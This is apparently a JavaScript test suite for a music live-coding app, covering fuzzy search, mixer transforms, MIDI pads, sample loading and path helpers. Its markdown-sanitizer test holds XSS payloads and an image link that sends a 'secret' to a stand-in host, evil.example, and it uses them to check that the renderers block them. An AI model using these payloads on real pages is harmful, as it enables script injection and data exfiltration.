/** Core pure-logic UI helpers: fuzzy ranking, HTML escaping, and mixer track transforms. */
import assert from 'node:assert/strict';
import {after, test} from 'node:test';
import {fileURLToPath} from 'node:url';
import {createServer} from 'vite';

const server = await createServer({
    root: fileURLToPath(new URL('..', import.meta.url)),
    configFile: false,
    logLevel: 'error',
    appType: 'custom',
    server: {middlewareMode: true, hmr: false, watch: null},
    optimizeDeps: {noDiscovery: true, include: []},
});
after(() => server.close());
globalThis.window = {};
after(() => { delete globalThis.window; });

const {scoreText} = await server.ssrLoadModule('/src/fuzzy.ts');
const {clampDescription, escapeHtml} = await server.ssrLoadModule('/src/html.ts');
const {renderDocToHtml, renderMarkdownToHtml} = await server.ssrLoadModule('/src/markdown.ts');
const {parseTracks, mixer} = await server.ssrLoadModule('/src/mixer.ts');
const {basename, dirname, relativePath} = await server.ssrLoadModule('/src/paths.ts');
const {alpha, mix, toRgb} = await server.ssrLoadModule('/src/desktop-theme.ts');
const {buildShareUrl, encodeSharedCode, readSharedCode} = await server.ssrLoadModule('/src/share-url.ts');
const {SampleLoader} = await server.ssrLoadModule('/sample-loader.ts');
const {MidiPads} = await server.ssrLoadModule('/src/midi-pads.ts');
const {MidiCapture} = await server.ssrLoadModule('/src/midi-capture.ts');
const {deviceSignature} = await server.ssrLoadModule('/src/midi-input.ts');
const {findMatchingToolRow} = await server.ssrLoadModule('/src/ai-tool-row.ts');
const {WEB_LIBRARY_ROOT, webCommand} = await server.ssrLoadModule('/src/web-backend.ts');
const {depthFromRoot, isSameOrWithin, parentDirOf, resolveOwningRoot} = await server.ssrLoadModule('/src/file-explorer.ts');

test('scoreText ranks exact > prefix > substring > subtitle > subsequence > miss', () => {
    const exact = scoreText('Save', '', 'save');
    const prefix = scoreText('Save As…', '', 'save');
    const substring = scoreText('Autosave Session', '', 'save');
    const subtitle = scoreText('File', 'save current', 'save');
    const subseq = scoreText('Show All Visual Effects', '', 'save');
    const miss = scoreText('Play / Pause', 'transport', 'save');

    assert.ok(exact > prefix);
    assert.ok(prefix > substring);
    assert.ok(substring > subtitle);
    assert.ok(subtitle > subseq);
    assert.ok(subseq > miss);
    assert.equal(miss, 0);
});

test('escapeHtml escapes all five HTML-significant characters', () => {
    assert.equal(
        escapeHtml(`<script a="1" b='2'>&</script>`),
        '&lt;script a=&quot;1&quot; b=&#39;2&#39;&gt;&amp;&lt;/script&gt;',
    );
});

test('parseTracks finds $: tracks and labels them from comments or sounds', () => {
    const song = [
        'setbpm(124);',
        '',
        '// Kick & hat',
        '$: s("bd*4, hh*8")',
        '',
        '$: note("c2 g1").s("sawtooth")',
    ].join('\n');
    const tracks = parseTracks(song);
    assert.equal(tracks.length, 2);
    assert.equal(tracks[0].label, 'Kick & hat');
    assert.equal(tracks[1].label, 'sawtooth');
    assert.equal(song.slice(tracks[0].start, tracks[0].end).trim(), '$: s("bd*4, hh*8")');
});

test('mixer.transform preserves exact character offsets when muting a track', () => {
    const song = [
        'setbpm(124);',
        '$: s("bd*4")',
        '$: note("c3 e3").s("sawtooth")',
    ].join('\n');
    mixer.reset();
    mixer.refresh(song);
    mixer.toggleMute(0);
    const out = mixer.transform(song);
    assert.equal(out.length, song.length);
    assert.equal(out.indexOf('$: note("c3 e3")'), song.indexOf('$: note("c3 e3")'));
    assert.ok(!out.includes('bd*4'));
    mixer.reset();
});

test('path helpers handle POSIX and Windows separators', () => {
    assert.equal(basename('/Users/me/Music/demo.wav'), 'demo.wav');
    assert.equal(basename('C:\\Music\\demo.wav'), 'demo.wav');
    assert.equal(dirname('/Users/me/Music/demo.wav'), '/Users/me/Music');
    assert.equal(dirname('/demo.wav'), '/');
    assert.equal(dirname('demo.wav'), '');
    assert.equal(relativePath('/a/b', '/a/c/d.strudel'), '../c/d.strudel');
});

test('desktop-theme color helpers parse and blend hex colors safely', () => {
    assert.deepEqual(toRgb('#ff8000'), [255, 128, 0]);
    assert.equal(toRgb('not-a-color'), null);
    assert.equal(alpha('#00ff80', 0.5), 'rgba(0, 255, 128, 0.5)');
    assert.equal(mix('#000000', '#ffffff', 0.5), 'rgb(128, 128, 128)');
    assert.equal(mix('#000000', 'bad', 0.5), null);
});

test('share-url round-trips compressed Strudel patterns and strips ?open= query', async () => {
    const song = '// Neon jam — 124 BPM\nsetcpm(31)\n$: s("bd*4, ~ sd ~ sd").bank("RolandTR909")\n$: note("c2 eb2 g2 bb2").s("sawtooth").lpf(800)\n';
    const url = await buildShareUrl(song, 'https://cycletron.naderlabs.io/play/?open=Showcase/demo.strudel');
    const parsed = new URL(url);
    assert.equal(parsed.search, '');
    assert.ok(parsed.hash.startsWith('#code='));
    assert.equal(await readSharedCode(parsed.hash), song);

    // Non-code and corrupt hashes fail cleanly to null.
    assert.equal(await readSharedCode(''), null);
    assert.equal(await readSharedCode('#other=abc'), null);
    assert.equal(await readSharedCode('#code=!!!not-valid-deflate!!!'), null);
    assert.ok((await encodeSharedCode(song)).length > 0);
});

test('renderMarkdownToHtml and renderDocToHtml neutralize raw HTML XSS, javascript: URLs, and external image exfiltration', () => {
    const payloads = [
        '<img src=x onerror=alert(1)>',
        '<script>alert(1)</script>',
        '<svg onload=alert(1)>',
    ];
    for (const payload of payloads) {
        const chatHtml = renderMarkdownToHtml(`Hello ${payload}`);
        const docHtml = renderDocToHtml(`# Title\n\n${payload}`);
        assert.ok(!chatHtml.includes('<script'), `chat leaked script: ${chatHtml}`);
        assert.ok(!chatHtml.includes('<img'), `chat leaked img: ${chatHtml}`);
        assert.ok(!chatHtml.includes('<svg'), `chat leaked svg: ${chatHtml}`);
        assert.ok(!docHtml.includes('<script'), `doc leaked script: ${docHtml}`);
        assert.ok(!docHtml.includes('<img'), `doc leaked img: ${docHtml}`);
        assert.ok(!docHtml.includes('<svg'), `doc leaked svg: ${docHtml}`);
    }

    // javascript: links are stripped to inert label text in both renderers.
    const jsLinkChat = renderMarkdownToHtml('[Click me](javascript:alert(1))');
    const jsLinkDoc = renderDocToHtml('[Click me](javascript:alert(1))');
    assert.ok(!jsLinkChat.includes('javascript:'), jsLinkChat);
    assert.ok(!jsLinkChat.includes('<a '), jsLinkChat);
    assert.ok(!jsLinkDoc.includes('javascript:'), jsLinkDoc);
    assert.ok(!jsLinkDoc.includes('<a '), jsLinkDoc);

    // External markdown images must NOT render <img> tags (blocks automatic GET exfiltration).
    const leakMd = '![secret](https://evil.example/leak?buf=secret)';
    const chatImg = renderMarkdownToHtml(leakMd);
    const docImg = renderDocToHtml(leakMd);
    assert.ok(!chatImg.includes('<img'), `chat auto-loaded external image: ${chatImg}`);
    assert.ok(chatImg.includes('[image: secret]'), chatImg);
    assert.ok(!docImg.includes('<img'), `doc auto-loaded external image: ${docImg}`);

    // Protocol-relative and non-image data: URLs are also blocked in docs.
    assert.ok(!renderDocToHtml('![x](//evil.example/leak.png)').includes('<img'));
    assert.ok(!renderDocToHtml('![x](data:text/html,<script>alert(1)</script>)').includes('<img'));

    // Relative and data:image/ URLs remain allowed in shipped docs.
    assert.ok(renderDocToHtml('![diagram](./images/arch.png)').includes('<img src="./images/arch.png"'));
    assert.ok(renderDocToHtml('![dot](data:image/png;base64,iVBORw0KGgo=)').includes('<img src="data:image/png;base64,iVBORw0KGgo="'));
});

test('clampDescription enforces both line and character bounds', () => {
    const multiline = ['line 1', 'line 2', 'line 3', 'line 4', 'line 5', 'line 6'].join('\n');
    const clamped3 = clampDescription(multiline, 240, 3);
    assert.equal(clamped3.split('\n').length, 3);
    assert.ok(clamped3.length <= 240);
    assert.ok(clamped3.endsWith('…'));

    const longSingle = 'x'.repeat(500);
    const clamped280 = clampDescription(longSingle, 280, 4);
    assert.ok(clamped280.length <= 280);
    assert.ok(clamped280.endsWith('…'));
});

test('SampleLoader.loadManifestBank preserves array :n indices with silent placeholder on partial decode failure', async () => {
    const batches = [];
    const fakeCtx = {
        sampleRate: 48_000,
        async decodeAudioData(buf) {
            const view = new Uint8Array(buf);
            if (view[0] === 0xff) throw new Error('corrupt audio');
            const samples = new Float32Array([view[0] / 100]);
            return {
                numberOfChannels: 1,
                length: samples.length,
                sampleRate: 48_000,
                getChannelData: () => samples,
            };
        },
        createBuffer(channels, length, sampleRate) {
            const silent = new Float32Array(length);
            return {
                numberOfChannels: channels,
                length,
                sampleRate,
                getChannelData: () => silent,
            };
        },
    };
    const fakeAudioMgr = {
        sendSampleBatch(items) {
            batches.push(items);
        },
    };
    const loader = new SampleLoader({}, fakeCtx, fakeAudioMgr);

    // Middle sample fails: `:0` and `:2` stay at batch positions 0 and 2, with a 1-sample silent placeholder at 1.
    const count = await loader.loadManifestBank(
        'kit',
        ['zero.wav', 'bad.wav', 'two.wav'],
        async (p) => new Uint8Array([p === 'bad.wav' ? 0xff : p === 'zero.wav' ? 10 : 20]).buffer,
    );
    assert.equal(count, 2);
    assert.equal(batches.length, 1);
    assert.equal(batches[0].length, 3);
    assert.ok(Math.abs(batches[0][0].audioBuffer.getChannelData(0)[0] - 0.1) < 1e-6);
    assert.equal(batches[0][1].audioBuffer.getChannelData(0)[0], 0);
    assert.equal(batches[0][1].audioBuffer.length, 1);
    assert.ok(Math.abs(batches[0][2].audioBuffer.getChannelData(0)[0] - 0.2) < 1e-6);

    // Total failure commits nothing and returns 0 so caller retries with backoff.
    const zero = await loader.loadManifestBank(
        'broken',
        ['a.wav', 'b.wav'],
        async () => new Uint8Array([0xff]).buffer,
    );
    assert.equal(zero, 0);
    assert.equal(batches.length, 1);
});

test('MidiPads fires CC actions only on rising edge across 64 and never swallows note_off during Learn', () => {
    let toggles = 0;
    let hushes = 0;
    globalThis.window = {
        strudelApp: {
            togglePlayPause: () => { toggles++; },
            audioManager: {sendFlushPending: () => { hushes++; }},
        },
    };

    const pads = new MidiPads();
    pads.setAssignments([
        {trigger: {kind: 'cc', value: 64}, action: 'togglePlay'},
        {trigger: {kind: 'cc', value: 65}, action: 'hush'},
    ]);

    const cc = (note, velocity, channel = 1) => ({
        event_type: 'cc', note, velocity, channel, device_name: 'Pad', timestamp: 1000,
    });

    // Momentary button press (127) fires once; release (0) does NOT double-fire.
    assert.equal(pads.handle(cc(64, 127)), true);
    assert.equal(toggles, 1);
    assert.equal(pads.handle(cc(64, 0)), false);
    assert.equal(toggles, 1);

    // Continuous sweep above 64 fires only on crossing 64 upward.
    assert.equal(pads.handle(cc(64, 70)), true);
    assert.equal(pads.handle(cc(64, 95)), false);
    assert.equal(pads.handle(cc(64, 127)), false);
    assert.equal(toggles, 2);

    // Second assignment (hush -> sendFlushPending) is not starved by earlier CC checks.
    assert.equal(pads.handle(cc(65, 127)), true);
    assert.equal(hushes, 1);

    // During Pad Learn, note_off is NOT swallowed so held monitor/capture notes can release,
    // and CC button release (0) does not bind prematurely.
    pads.startLearn('stop');
    assert.equal(
        pads.handle({event_type: 'note_off', note: 60, velocity: 0, channel: 1, device_name: 'Pad', timestamp: 1010}),
        false,
    );
    assert.equal(pads.isLearning(), true);
    assert.equal(pads.handle(cc(64, 0)), false);
    assert.equal(pads.isLearning(), true);
    assert.equal(pads.handle(cc(77, 127)), true);
    assert.equal(pads.isLearning(), false);
    assert.deepEqual(pads.assignmentFor('stop')?.trigger, {kind: 'cc', value: 77});

    assert.equal(
        deviceSignature([{id: '0', name: 'KeyStep'}, {id: '1', name: 'Launchpad'}]),
        '0:KeyStep|1:Launchpad',
    );
    globalThis.window = {};
});

test('MidiCapture auto-clears stale takes after >2 idle bars and preserves held chord duration at commit', () => {
    globalThis.window = {strudelApp: {scheduler: {tempo: {bpm: 120}}}};
    const cap = new MidiCapture();

    // Old phrase at t = 1000..1250 ms.
    cap.noteOn(60, 100, 1_000);
    cap.noteOff(60, 1_250);
    assert.equal(cap.count(), 1);

    // >2 bars later at 120 BPM (2 bars = 4000 ms): new phrase at t = 10_000 ms clears the old phrase
    // instead of emitting silent rest bars between them.
    cap.noteOn(64, 100, 10_000);
    cap.noteOn(67, 100, 10_010);
    assert.equal(cap.count(), 2);

    // Held for 1000 ms (half a 4/4 bar = 8 sixteenth slots at 120 BPM) when committed at now = 11_000.
    const strudel = cap.toStrudel('gm_piano', 11_000);
    assert.equal(
        strudel,
        'note("[e4,g4] _ _ _ _ _ _ _ ~ ~ ~ ~ ~ ~ ~ ~").sound("gm_piano")',
    );
    globalThis.window = {};
});

test('findMatchingToolRow handles special characters and prefers unfinished rows on duplicate IDs', () => {
    const mkRow = (id, pending) => ({
        dataset: {toolId: id},
        classList: {
            contains: (cls) => cls === 'ai-tool-pending' && pending,
        },
    });
    const finished = mkRow('call_"1"]\\x', false);
    const pending = mkRow('call_"1"]\\x', true);
    const container = {
        querySelectorAll: () => [finished, pending],
    };
    assert.equal(findMatchingToolRow(container, 'call_"1"]\\x'), pending);
    assert.equal(findMatchingToolRow({querySelectorAll: () => [finished]}, 'call_"1"]\\x'), finished);
    assert.equal(findMatchingToolRow(container, 'missing'), null);
});

test('web-backend get_workspace_roots returns read-only library root with empty attached folders', async () => {
    const roots = await webCommand('get_workspace_roots');
    assert.deepEqual(roots, {library_root: WEB_LIBRARY_ROOT, folders: []});
});

test('multi-root explorer path helpers guard sibling prefixes, nested roots, and Windows roots', () => {
    assert.equal(isSameOrWithin('/Users/me/Song', '/Users/me/Songs/a.strudel'), false);
    assert.equal(isSameOrWithin('/Users/me/Songs/', '/Users/me/Songs/a.strudel'), true);
    assert.equal(isSameOrWithin('C:\\Music\\Set', 'C:\\Music\\Set\\opener.strudel'), true);
    assert.equal(isSameOrWithin('C:\\Music\\Set', 'C:\\Music\\Setlist\\opener.strudel'), false);

    const roots = ['/Users/me/Music', '/Users/me/Music/Cycletron'];
    assert.equal(resolveOwningRoot('/Users/me/Music/Cycletron/Demos/a.strudel', roots), '/Users/me/Music/Cycletron');
    assert.equal(resolveOwningRoot('/Users/me/Music/Album/track1.strudel', roots), '/Users/me/Music');
    assert.equal(resolveOwningRoot('/tmp/outside.strudel', roots), null);

    assert.equal(parentDirOf('/Users/me/Music/a.strudel'), '/Users/me/Music');
    assert.equal(parentDirOf('/top'), '/');
    assert.equal(parentDirOf('C:\\Set'), 'C:\\');
    assert.equal(depthFromRoot('/Users/me/Music/Sub/Deep', '/Users/me/Music'), 2);
    assert.equal(depthFromRoot('/Users/me/Music', '/Users/me/Music'), 0);
});
